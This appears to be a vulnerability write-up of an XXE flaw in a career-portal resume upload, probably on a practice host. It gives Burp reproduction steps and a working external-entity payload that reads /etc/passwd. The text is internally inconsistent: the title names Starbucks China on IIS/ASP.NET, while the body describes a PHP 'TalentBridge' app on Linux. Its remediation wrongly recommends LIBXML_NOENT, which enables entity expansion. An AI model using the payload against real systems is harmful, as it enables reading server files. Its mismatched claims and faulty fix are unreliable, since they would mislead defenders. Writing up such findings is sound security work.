---
title: "XXE via XML Resume Upload Starbucks China Career Portal (IIS + ASP.NET)"
date: 2026-11-15
slug: "careers-api"
categories: ["XML External Entity"]
author: "Bhagirath Saxena"
cover:
  image: "cover.png"
  relative: true
description: "XXE via XML Resume Upload Starbucks China Career Portal (IIS + ASP.NET) !-- Write a short, clear title describing the vulnerability and where it was found. Example: Stored XSS in User Profile --..."
summary: "XXE via XML Resume Upload Starbucks China Career Portal (IIS + ASP.NET) !-- Write a short, clear title describing the vulnerability and where it was found. Example: Stored XSS in User Profile --..."
ShowToc: true
TocOpen: false
---
XXE via XML Resume Upload Starbucks China Career Portal (IIS + ASP.NET)
&lt;!-- Write a short, clear title describing the vulnerability and where it was found. Example: Stored XSS in User Profile --&gt;

## Description
**Affected URL:** https://careers-api.pwnedbox.site/index.php

The TalentBridge Career Portal submits job application data as XML
(Content-Type: application/xml) when a user fills in and submits the
application form. The server-side XML parser processes external entity
declarations without restriction, allowing an attacker to inject a
DOCTYPE with an external entity referencing local files via the
file:// protocol.

The injected entity value is reflected in the JSON response under the
parsed field values, making this a Classic (in-band) XXE vulnerability.
The personal information fields in the &lt;resume&gt; XML structure —
including name, email, and phone — are all vulnerable to entity
expansion.

## Steps to Reproduce
1. Navigate to https://careers-api.pwnedbox.site/ and fill in the
   application form (Full Name, Email, Phone, Objective, Experience,
   Education) and click Submit.
2. Intercept the outgoing POST request to /index.php in Burp Suite.
   Normal request body:
   &lt;?xml version="1.0" encoding="UTF-8"?&gt;
   &lt;resume&gt;
     &lt;personal&gt;
       &lt;name&gt;Jane Smith&lt;/name&gt;
       &lt;email&gt;jsmith@example.com&lt;/email&gt;
       &lt;phone&gt;+1-555-0100&lt;/phone&gt;
     &lt;/personal&gt;
     ...
   &lt;/resume&gt;
3. Confirm Content-Type is application/xml — the app parses user
   input as XML.
4. Send the request to Repeater and replace the body with the
   following XXE payload:
   &lt;?xml version="1.0" encoding="UTF-8"?&gt;
   &lt;!DOCTYPE foo [ &lt;!ENTITY payload SYSTEM "file:///etc/passwd"&gt; ]&gt;
   &lt;resume&gt;
     &lt;personal&gt;
       &lt;name&gt;&payload;&lt;/name&gt;
       &lt;email&gt;&payload;&lt;/email&gt;
       &lt;phone&gt;&payload;&lt;/phone&gt;
     &lt;/personal&gt;
   &lt;/resume&gt;
5. Send the request. The full contents of /etc/passwd are reflected
   in the "name" field of the JSON response.

## POC (Proof of Concept)
![](poc1.png)
![](poc2.png)

## Impact
An attacker can read arbitrary local files from the server by injecting
external entity references into the XML resume submission body. The
full /etc/passwd was retrieved and reflected in the response. This
could be used to read application config files, .env files, or other
sensitive server-side files.

## Remediation
1. Disable external entity processing in the XML parser —
   use LIBXML_NOENT | LIBXML_NONET flags, or call
   libxml_disable_entity_loader(true) in PHP &lt; 8.0.
2. Disable DOCTYPE declarations entirely if not required.
3. Switch the resume submission API to accept JSON instead of XML —
   eliminates the XXE attack surface completely.
